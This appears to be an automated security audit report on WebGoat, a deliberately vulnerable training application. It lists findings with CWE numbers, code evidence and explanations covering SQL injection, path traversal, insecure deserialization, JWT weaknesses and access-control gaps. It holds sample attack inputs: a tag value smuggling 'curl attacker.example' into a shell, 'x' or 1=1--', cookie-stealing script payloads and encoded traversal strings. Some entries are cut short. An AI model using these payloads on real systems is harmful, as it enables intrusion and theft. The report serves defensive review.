
## .github/workflows/build.yml



### HIGH Untrusted local action execution in pull request workflow
- **File**: `.github/workflows/build.yml:25`
- **CWE**: CWE-829
- **Evidence**:
```
              -   name: Setup Java
                  uses: ./.github/actions/java-setup
```
- **Explanation**: The workflow is triggered by `pull_request` (line 3), so it can run for untrusted pull requests from forks. Because `actions/checkout` checks out the pull request content, a malicious PR can modify the local action at `.github/actions/java-setup` to execute arbitrary code in the CI environment. The action runs with the workflow’s `GITHUB_TOKEN`, allowing an attacker to exfiltrate secrets, access repository data, or compromise the build pipeline.

## .github/workflows/release.yml



### HIGH GitHub Actions command injection via untrusted tag name
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is attacker-controllable by anyone who can push a tag to the repository. It is interpolated directly into a shell command without sanitization or safe quoting. A tag such as `v$(curl attacker.example)` or a tag containing shell metacharacters can execute arbitrary commands in the release job. The job has `contents: write`, DockerHub credentials, and publishes Docker images and a release, so the attacker can exfiltrate secrets, push malicious artifacts, and tamper with the release.

## Dockerfile



## pom.xml



## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java



### HIGH Insecure deserialization leading to OS command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
    private void readObject(ObjectInputStream stream) throws Exception {
      // unserialize data so taskName and taskAction are available
      stream.defaultReadObject();
  
      // do something with the data
      log.info("restoring task: {}", taskName);
      log.info("restoring time: {}", requestedExecutionTime);
  
      if (requestedExecutionTime != null
          && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
              || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
        // do nothing is the time is not within 10 minutes after the object has been created
        log.debug(this.toString());
        throw new IllegalArgumentException("outdated");
      }
  
      // condition is here to prevent you from destroying the goat altogether
      if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
          && taskAction.length() < 22) {
        log.info("about to execute: {}", taskAction);
        try {
          Process p = Runtime.getRuntime().exec(taskAction);
          BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
          String line = null;
          while ((line = in.readLine()) != null) {
            log.info(line);
          }
        } catch (IOException e) {
          log.error("IO Exception", e);
        }
      }
    }
```
- **Explanation**: An attacker who can supply a serialized `VulnerableTaskHolder` object to any code path that deserializes untrusted input can control `taskAction` and `requestedExecutionTime`. By setting `requestedExecutionTime` to the current time and choosing a `taskAction` such as `sleep 999999` or `ping -c 999 127.0.0.1`, the attacker bypasses the weak time check and causes the application to execute an OS command during deserialization. Although the command is restricted to `sleep`/`ping` and a short length, this still allows command execution with the application’s privileges and can be used for denial of service, network probing, or resource exhaustion.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java



### HIGH Path traversal in Thymeleaf lesson template resolver
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
resourceLoader.getResource("classpath:" + resourceName).getInputStream()
```
- **Explanation**: The resolver builds a classpath resource directly from the Thymeleaf `resourceName` without validating or restricting it to the intended lesson template directory. An attacker who can influence the template name (e.g., via a user-controlled view name or `th:insert`/`th:replace` expression) can supply `../` sequences to read arbitrary classpath resources, potentially disclosing configuration files, credentials, or other sensitive data. The resolver should reject path traversal and only allow resources under the expected lesson template path.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java



### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: The application uses a no-op password encoder, so user passwords are compared in cleartext. An attacker who obtains the user store, backup, logs, or a database dump can read valid credentials and authenticate as users, including administrators.

### [HIGH] Unauthenticated access to Spring Boot Actuator endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
                  auth.requestMatchers(
                          "/favicon.ico",
                          "/css/**",
                          "/images/**",
                          "/js/**",
                          "/fonts/**",
                          "/plugins/**",
                          "/proxy.pac",
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: All actuator endpoints are publicly accessible. If endpoints such as env, heapdump, configprops, mappings, loggers, or shutdown are enabled, an unauthenticated attacker can disclose configuration and secrets, download a heap dump containing credentials or session data, change log levels, or shut down the application.

### [MEDIUM] Cross-Site Request Forgery protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Session-based authentication is used for protected endpoints, but CSRF protection is disabled globally. An attacker can craft a malicious page that causes an authenticated user's browser to submit state-changing requests to endpoints such as /service/admin/**, leading to unauthorized administrative actions.

### [MEDIUM] Unauthenticated mail injection endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: The mail delivery endpoint accepts unauthenticated POST requests. Any external attacker can send arbitrary mail to user mailboxes, enabling phishing, spam, or manipulation of lesson state without needing valid credentials.

### [LOW] Security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security response headers removes protections such as X-Frame-Options, Content-Security-Policy, Strict-Transport-Security, and X-Content-Type-Options. This increases the likelihood of clickjacking, MIME type sniffing, and successful cross-site scripting attacks.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java



### [HIGH] Missing authorization allows deletion of all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```
    @DeleteMapping("/mail")
    @ResponseStatus(HttpStatus.ACCEPTED)
    public void deleteAllMail() {
      mailboxRepository.deleteAll();
    }
```
- **Explanation**: The DELETE endpoint does not identify the authenticated user or restrict the operation to that user's mailbox. Any caller that can reach the endpoint can invoke `mailboxRepository.deleteAll()`, destroying mail for every recipient. This is a broken access control / insufficient authorization flaw leading to mass data loss and denial of service for other users.

### [MEDIUM] Missing authorization allows arbitrary mail creation and sender spoofing
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862
- **Evidence**:
```
    @PostMapping("/mail")
    @ResponseStatus(HttpStatus.CREATED)
    public void sendEmail(@RequestBody Email email) {
      // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
      // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
      email.setTime(LocalDateTime.now());
      mailboxRepository.save(email);
    }
```
- **Explanation**: The endpoint accepts an arbitrary `Email` object from the request body and persists it without validating that the sender is the authenticated user or that the recipient is authorized. An attacker can create mailbox entries for any recipient, spoof the sender, spam or phish users, and manipulate lesson state.

## src/main/java/org/owasp/webgoat/container/users/UserService.java



### [CRITICAL] SQL injection
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement without validation or escaping. An attacker who can supply a username containing a double quote can terminate the quoted identifier and inject additional SQL executed with the application database privileges (`dba`). This can lead to arbitrary data access, modification or deletion, and potentially further compromise of the database.

### [HIGH] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
    /**
     * Resets the password of an existing user.
     *
     * @param username the username whose password should be reset
     * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
     *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
     * @throws UsernameNotFoundException when the user does not exist
     */
    public void resetPassword(String username, String newPassword) {
      WebGoatUser existing = userRepository.findByUsername(username);
      if (existing == null) {
        throw new UsernameNotFoundException("User not found: " + username);
      }
      userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
    }
```
- **Explanation**: Passwords are stored in clear text because the application uses `NoOpPasswordEncoder` and the reset method saves the supplied password unchanged. If the database, backup, or log is compromised, all user credentials are exposed, enabling account takeover and lateral movement.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java



### [CRITICAL] Authentication bypass due to incomplete security question validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
      // short circuit if no questions are submitted
      if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
        return false;
      }

      if (submittedQuestions.containsKey("secQuestion0")
          && !submittedQuestions
              .get("secQuestion0")
              .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
        return false;
      }

      if (submittedQuestions.containsKey("secQuestion1")
          && !submittedQuestions
              .get("secQuestion1")
              .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
        return false;
      }

      // else
      return true;
    }
```
- **Explanation**: An attacker can bypass account verification by submitting any two arbitrary key/value pairs, such as `{"a":"1","b":"2"}`. The size check passes, but because the submitted map does not contain `secQuestion0` or `secQuestion1`, the answer comparisons are skipped and the method returns `true`. The method also ignores the supplied `userId` and always checks the hard-coded `verifyUserId`, allowing verification to succeed without knowing the required security answers.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java



### HIGH SQL injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: Although `username_login` is constrained to the literal value `Larry`, `password_login` is attacker-controlled and concatenated directly into the SQL statement. The use of `PreparedStatement` is ineffective because no bind parameters (`?`) are used. An attacker can supply a payload such as `x' or 1=1--` in `password_login`, causing the query to return a row and bypass the intended check, resulting in unauthorized success and flag disclosure. Depending on the database backend, this could also enable blind SQL injection for data extraction.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



### MEDIUM Weak RSA

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java



### MEDIUM Use of a Broken or Risky Cryptographic Algorithm
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
        MessageDigest md = MessageDigest.getInstance("MD5");
```
- **Explanation**: MD5 is cryptographically broken and computationally fast. An attacker who obtains the hash returned by `/crypto/hashing/md5` can brute-force or rainbow-table the short secret and recover it, defeating any protection that relies on the hash.

### LOW Use of One-Way Hash without a Salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:83`
- **CWE**: CWE-759
- **Evidence**:
```
    public static String getHash(String secret, String algorithm) throws NoSuchAlgorithmException {
      MessageDigest md = MessageDigest.getInstance(algorithm);
      md.update(secret.getBytes());
      byte[] digest = md.digest();
      return DatatypeConverter.printHexBinary(digest).toUpperCase();
    }
```
- **Explanation**: The hash is computed directly from the secret without a salt or key. For the SHA-256 endpoint, an attacker can precompute hashes of likely secrets and match the returned hash; identical secrets always produce identical hashes, making offline cracking trivial.

### LOW Use of Insufficiently Random Values
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```
        String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure. Its state can be predicted from observed outputs or a known seed, allowing an attacker to predict the selected secret. Although the hash is also exposed, using a predictable PRNG for security-relevant secret selection is a concrete weakness.

### LOW Use of Hard-coded Credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
    public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The possible secrets are hard-coded and consist of common weak passwords. An attacker who knows the list can precompute hashes and trivially identify the selected secret; if source code is exposed, the entire secret space is known.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java



### HIGH Private key disclosure
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:39`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: The endpoint returns the session’s RSA private key in PEM form to the client. An attacker who can access this endpoint, or who compromises the session/client, can obtain the private key and use it to forge signatures for that key, undermining the integrity guarantees of the signing workflow. Private keys must never be exposed to the client; only public keys or signed operations should be returned.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java



### CRITICAL Insecure deserialization of untrusted data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```
      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The endpoint accepts a user-controlled `token`, Base64-decodes it, and passes the result directly to `ObjectInputStream.readObject()`. An attacker can supply a malicious serialized object that triggers `readObject()`, `readResolve()`, or other deserialization callbacks during processing. The later `instanceof VulnerableTaskHolder` check occurs after deserialization has already started and does not prevent exploitation. If the application classpath contains exploitable gadget classes, this can lead to remote code execution, data theft, or denial of service.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java



### [HIGH] Predictable session identifier generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
  protected static final int MAX_SESSIONS = 50;

  private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are generated from a non-secure, monotonically increasing counter combined with the current epoch millisecond. `java.util.Random` is not cryptographically secure, and the counter/time format makes identifiers predictable once an attacker observes one valid ID or can infer the counter value. Because `authenticate()` treats any supplied `authentication.getId()` that exists in `sessions` as authenticated, an attacker who predicts or brute-forces one of the at most 50 active IDs can hijack a session and authenticate as that session. Session tokens should be generated with a cryptographically secure random source and be sufficiently long and unpredictable.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java



### HIGH Insecure Direct Object Reference / Broken Access Control
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
  // everyone, right?
  // Except that this is a vulnerable app ... so we will
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an arbitrary `userId` from the URL path and updates profile data for that user without verifying that the authenticated user is authorized to modify that specific profile. An attacker can replace `userId` with another user's identifier and submit a crafted `UserProfile` JSON body to modify that user's `color` and `role`. This is a classic IDOR / broken access control flaw and can lead to unauthorized data modification, potential privilege escalation if the role value is trusted elsewhere, or exposure of other users' profile data through the response.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java



### [MEDIUM] IDOR allowing access to another user's profile
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639
- **Evidence**:
```java
        if (userId != null && !userId.equals(authUserId)) {
          // on the right track
          UserProfile requestedProfile = new UserProfile(userId);
          // secure code would ensure there was a horizontal access control check prior to dishing up
          // the requested profile
          if (requestedProfile.getUserId() != null
              && requestedProfile.getUserId().equals("2342388")) {
            return success(this)
                .feedback("idor.view.profile.success")
                .output(requestedProfile.profileToMap().toString())
                .build();
```
- **Explanation**: The endpoint only verifies that the requested `userId` is different from the authenticated user's ID, but it does not verify that the authenticated user is authorized to view that other user's profile. An attacker authenticated as `tom` can request `/IDOR/profile/2342388` and receive the profile data for another user, resulting in an insecure direct object reference and unauthorized disclosure of user profile information.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java



## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java



### CRITICAL Weak JWT signing secret enables token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37`
- **CWE**: CWE-330
- **Evidence**:
```
    public static final String[] SECRETS = {
      "victory", "business", "available", "shipping", "washington"
    };
    public static final String JWT_SECRET =
        TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 JWT signing key has only five possible values and is selected using non-cryptographic `Random`. An attacker can easily brute-force or enumerate the five base64-encoded keys, then forge a JWT containing the required claims and `username=WebGoat`, sign it with the recovered key, and submit it to `/JWT/secret` to bypass authentication and achieve the assignment success (or, in a production use, authenticate/privilege-escalate as an arbitrary user).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java



### CRITICAL JWT unsigned token accepted (alg none)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java



### [HIGH] SQL injection in JWT kid header handling
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the untrusted JWT header and concatenated into a JDBC query. An attacker can supply a crafted `kid` (for example using UNION-based SQL injection) to manipulate the query, extract or select arbitrary `jwt_keys` values, and then sign a JWT with a key they control or with a target user's key to forge claims such as `username=Tom`, bypassing JWT validation and accessing the endpoint.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java



### HIGH Sensitive Information Disclosure in Log File
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```
    public LogBleedingTask() {
      this.password = UUID.randomUUID().toString();
      log.info(
          "Password for Admin: {}",
          Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
    }
```
- **Explanation**: The application writes the Admin account password to the application log. Although the value is Base64-encoded, Base64 is a reversible encoding and provides no confidentiality. Any user or process that can read application logs can decode the password and authenticate as `Admin` through the `/LogSpoofing/log-bleeding` endpoint, leading to account takeover or unauthorized access to the lesson’s protected functionality.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java



### [HIGH] Reflected cross-site scripting via unsanitized username output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:32`
- **CWE**: CWE-79
- **Evidence**:
```java
      username = username.replace("\n", "<br/>");
      if (username.contains("<p>") || username.contains("<div>")) {
        return failed(this).output("Try to think of something simple ").build();
      }
      if (username.indexOf("<br/>") < username.indexOf("admin")) {
        return success(this).output(username).build();
      }
      return failed(this).output(username).build();
```
- **Explanation**: The endpoint reflects the user-supplied `username` value in the response output after only replacing newlines with `<br/>` and blocking the `<p>` and `<div>` tags. An attacker can supply a value such as `<br/>admin<script>alert(document.cookie)</script>` or `<br/>admin<img src=x onerror=alert(1)>`, which bypasses the limited blacklist and is returned in an HTML context. If the application renders this output without output encoding, the injected markup or script executes in the victim’s browser, enabling session theft, credential phishing, or other client-side attacks.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java



### MEDIUM Use of weak hash for password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```java
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The code derives a password hash using a single unsalted-key-stretched SHA-256 operation with a predictable/short salt. If this hash is exposed to an attacker (for example through the admin display, logs, or a database), it can be cracked offline at high speed with brute-force or rainbow-table attacks. Passwords should be hashed with a strong adaptive key-derivation function such as Argon2, bcrypt, scrypt, or PBKDF2 with a high iteration count and a unique random per-user salt.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java



### [LOW] Hardcoded password salts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-330
- **Evidence**:
```java
    public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
    public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password salts are hardcoded and shared rather than generated randomly per credential. If password hashes are exposed, an attacker can precompute or reuse cracking tables across all users using the same salt, making offline password cracking easier and reducing the effectiveness of the salt.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java



### [MEDIUM] Missing authorization on user listing endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {

  ModelAndView model = new ModelAndView();
  model.setViewName("list_users");
  List<User> allUsers = userRepository.findAllUsers();
  model.addObject("numUsers", allUsers.size());
  // add display user objects in place of direct users
  List<DisplayUser> displayUsers = new ArrayList<>();
  for (User user : allUsers) {
    displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
  }
  model.addObject("allUsers", displayUsers);

  return model;
}

@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both endpoints return all user records without checking the caller's identity or privileges. An attacker can enumerate all users and obtain whatever sensitive attributes are exposed by `DisplayUser`. The separate `usersFixed` endpoint, which enforces an admin check, shows that this listing is intended to be restricted.

### [CRITICAL] Missing authorization on user creation endpoint allows arbitrary user creation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
    log.error("Error creating new User", ex);
    return null;
  }
```
- **Explanation**: The endpoint persists a user supplied directly from the request body without verifying that the caller is authorized to create users, and it is also mapped to the `access-control/users-admin-fix` path. Any caller can create arbitrary accounts with chosen credentials. Because the full `User` object is bound and saved, privileged fields such as the admin flag exposed by `User.isAdmin()` can be set, allowing an attacker to create an administrator account and escalate privileges.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java



### [MEDIUM] Open redirect
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
return new ModelAndView("redirect:" + url);
```
- **Explanation**: The `url` request parameter is used directly in a `redirect:` ModelAndView without validation or allowlisting. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example` to make the application issue a 302 redirect to an untrusted external site. This can be used for phishing, bypassing trusted-domain checks, or deceiving users into believing the malicious destination is associated with the application.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java



_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java



### HIGH Path traversal via unsanitized file name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to construct a file path without validation or canonicalization. An attacker can supply path traversal sequences such as `../../` to escape the intended upload directory and create or overwrite arbitrary files that the application process can write to. This can lead to data corruption, privilege escalation, or remote code execution if a writable location such as a web application directory, cron directory, or configuration path is targeted.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java



### [HIGH] Insufficient path traversal sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
      return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The user-controlled `fullName` parameter is only sanitized by removing the literal substring `../`. This is not a reliable path traversal mitigation. An attacker can bypass it with values such as `....//`, which becomes `../` after the replacement, or with `..` and platform-specific separators such as `..\\` on Windows. If `super.execute()` uses the resulting value to construct a filesystem path, the uploaded file can be written outside the intended per-user directory, potentially overwriting application files or other user data and leading to information disclosure, data corruption, or remote code execution depending on what files can be replaced.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java



### HIGH Path traversal via percent-encoded query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:101`
- **CWE**: CWE-22
- **Evidence**:
```
      var queryParams = request.getQueryString();
      if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
        return ResponseEntity.badRequest()
            .body("Illegal characters are not allowed in the query params");
      }
      try {
        var id = request.getParameter("id");
        var catPicture =
            new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The validation checks the raw query string for literal `..` and `/`, but `request.getParameter("id")` decodes percent-encoded values. An attacker can supply a value such as `id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` (or encoded backslashes on Windows) so the raw check passes while the decoded value resolves outside `catPicturesDirectory`. The resulting path can be read by the endpoint, disclosing `path-traversal-secret.jpg` and other `.jpg` files outside the intended directory; non-matching traversed paths also trigger directory listing of the resolved parent directory.

### LOW Information exposure through directory listing
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:117`
- **CWE**: CWE-548
- **Evidence**:
```
        return ResponseEntity.status(HttpStatus.NOT_FOUND)
            .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
            .body(
                StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                    .getBytes());
```
- **Explanation**: When the requested file does not exist, the response body contains a comma-separated list of files in the parent directory of the resolved path. This exposes directory contents to any caller and, when combined with the path traversal issue, allows enumeration of arbitrary directories readable by the application process.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java



### CRITICAL Zip Slip (path traversal during zip extraction)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
